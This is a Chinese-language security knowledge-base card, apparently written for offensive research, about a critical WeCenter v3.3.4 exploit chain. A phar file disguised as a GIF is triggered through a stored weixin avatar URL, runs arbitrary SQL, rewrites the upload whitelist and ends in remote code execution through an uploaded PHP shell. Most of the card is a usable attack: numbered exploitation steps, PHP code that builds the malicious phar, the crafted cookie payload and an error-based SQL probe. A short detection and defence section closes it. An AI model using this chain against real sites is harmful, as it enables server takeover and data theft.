---
id: web-php-deserialization-wecenter-headimgurl-phar-awsmodel-sql-upload-rce
title: WeCenter v3.3.4 前台 phar 反序列化链：Cookie 微信绑定 headimgurl 入库，同步任务 file_get_contents(phar://) 触发 AWS_MODEL::__destruct 任意 SQL，改上传后缀白名单后 RCE
type: scenario
domain: web
path: web/php/deserialization
technique: wecenter-stored-headimgurl-phar-awsmodel-destruct-sql-upload-rce
tags:
- php
- phar
- deserialization
- wecenter
- cms
- cookie
- second-order
- sql
- file-upload
- rce
cve: []
severity: critical
confidence: high
affected_versions: v3.3.4（原文标题标注）
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1228
  verified_at: '2026-12-14T07:11:16+08:00'
  notes: 已对照原文与全部14张图核对：system.php手工反序列化验证、UPDATEXML报错回显root@localhost、_WXConnect Cookie中headimgurl=phar://入库、/account/ajax/synch_img触发SQL报错、general_log中UPDATE aws_system_setting.allowed_upload_types语句、白名单加php后上传shell.php并执行计算器，均与卡片一致；已把正文中synch_img的后台接口措辞修正为前台ajax同步接口；affected_versions=v3.3.4依据原文标题标注保留；未执行PoC
url: /docs/web/php/deserialization/web-php-deserialization-wecenter-headimgurl-phar-awsmodel-sql-upload-rce/
draft: false
kb_aliases:
- WeCenter phar 反序列化
- AWS_MODEL __destruct
- _shutdown_query 任意 SQL
- headimgurl 入库触发 phar
- synch_img phar
- allowed_upload_types 修改 getshell
- 前台 phar 到 RCE
---

# 一句话结论

WeCenter v3.3.4 前台账号可通过 `_WXConnect` Cookie 把任意字符串作为微信 `headimgurl` 经绑定接口写入 `users_weixin` 表，前台 ajax 同步头像接口 `/account/ajax/synch_img_action` 从库中取出该字段直接 `file_get_contents`；攻击者预先上传的 GIF 伪装 phar 被 `phar://` 解析后，元数据反序列化为 `AWS_MODEL` 对象，其 `__destruct` 把私有 `_shutdown_query` 数组逐条送入 `query()` 执行任意 SQL；再改写 `aws_system_setting.allowed_upload_types` 放入 php，即可在前台上传 PHP 文件 RCE。

# 原理

- **phar 触发**：PHP 打开 `phar://` 流时会反序列化 phar 文件的 metadata，与是否 `include` 无关；本链的流打开点是 `associate_remote_avatar()` 中的 `file_get_contents($headimgurl)`。
- **二次触发**：`headimgurl` 不是当次请求直接进入文件函数，而是先经微信绑定接口入库（`bind_account` 的 `insert('users_weixin', ...)`），再由同步任务出库消费——属于存储型/二次 phar 数据流，入库环节看起来"只是存字符串"，实际把危险值延后到消费点。
- **gadget**：`AWS_MODEL::__destruct()` 先 `master()` 再遍历 `$this->_shutdown_query` 调用 `$this->query($query)`；`query()` 对 SQL 不做任何过滤，直接 `$this->db()->query($sql)`，因此反序列化时控制该私有数组即获得任意 SQL 执行（`_shutdown_query` 为 private，序列化串中带空字节属性名）。
- **危害扩大**：上传后缀白名单存于 `aws_system_setting` 表（`varname=allowed_upload_types`，`value` 是序列化后的后缀字符串），任意 SQL 可直接 `UPDATE` 改写，解锁 php 后缀上传。

# 触发条件

- 开启注册或已有前台账号，且账号有文件上传权限（原文称默认安装均满足）。
- 恶意 phar 文件可通过 `phar://` 路径访问（相对 web 根或绝对路径均可），文件头可用 `GIF89a` + `__HALT_COMPILER();` 伪装。
- 同步接口 `/account/ajax/synch_img_action` 可被访问触发，且能查到 `is_del=0 and ISNULL(avatar_file)` 且 `users_weixin.headimgurl` 非空的用户行。
- 服务端 PHP 正常解析 `phar://`（默认开启；`phar.readonly` 只限制生成，不限制读取）。

# 利用步骤

1. 注册并登录前台，用编辑器上传功能（不要用头像上传）上传 GIF 伪装的 phar，metadata 为 `AWS_MODEL`，记录返回的 `/uploads/...` 路径。
2. 构造 `_WXConnect` Cookie：`access_token.openid` 非空、`access_user.nickname` 非空、`headimgurl=phar://<上传路径>`；Cookie 前缀取登录后实际 Cookie 名（`G_COOKIE_PREFIX`）。
3. 访问 `/m/weixin/binding_action`，`headimgurl` 被写入 `users_weixin` 表。
4. 访问 `/account/ajax/synch_img_action`，触发 `file_get_contents(phar://...)`，请求结束析构时执行 SQL。
5. 用 SQL 把 `allowed_upload_types` 改为含 php 的序列化串，随后前台上传 `.php` 文件并访问，得到命令执行。

# PoC

生成恶意 phar（SQL 中表前缀按目标调整）：

```php
class AWS_MODEL {
    private $_shutdown_query = array();
    public function __construct() {
        $exts = "jpg,jpeg,png,gif,zip,doc,docx,rar,pdf,psd,php";
        $this->_shutdown_query['test'] =
          "UPDATE `aws_system_setting` SET `value` = '".serialize($exts)."' WHERE (`varname` = 'allowed_upload_types')";
    }
}
$p = new Phar("p.phar"); $p->startBuffering();
$p->setStub("GIF89a"."__HALT_COMPILER();");
$p->setMetadata(new AWS_MODEL); $p->addFromString("t.txt","x"); $p->stopBuffering();
rename("p.phar","p.gif");
```

Cookie 载荷：

```json
{"access_token":{"openid":"1"},"access_user":{"openid":1,"nickname":"x","headimgurl":"phar://uploads/question/<日期>/<文件名>.gif"}}
```

验证任意 SQL 时可先用报错注入语句（如 `UPDATEXML(1,concat(0xa,user()),1)`）确认执行，再改写白名单。

# 变体与关联

- 任意 SQL 可替换为其他目标：改管理员密码/插入管理员、读取数据、DB 权限允许时写文件。
- 若头像 URL 直接取自请求参数而非入库，则退化为普通 phar 触发，参见 [[web-php-deserialization-phar-read-uploaded-image-pop-chain]]。
- phar 伪装与后缀技巧参见 [[web-php-deserialization-phar-gif8-stub-inner-php-suffix-bypass]]；通用二次触发模式见 [[web-php-deserialization-stored-db-url-sync-task-phar-trigger]]。

# 检测与防御

- 删除/禁用 `synch_img` 动作，或限制仅后台定时执行；对取出的 URL 做协议白名单（只允许 http/https），拒绝 `phar://` 等包装器。
- URL 字段写入侧同样校验协议与格式，库内数据不视为可信。
- 监控 `aws_system_setting` 中 `allowed_upload_types` 的非预期变更；上传目录禁止 PHP 解析。
- 审计特征：`_WXConnect` Cookie 或 `users_weixin.headimgurl` 出现 `phar://`；同步接口响应数据库报错。
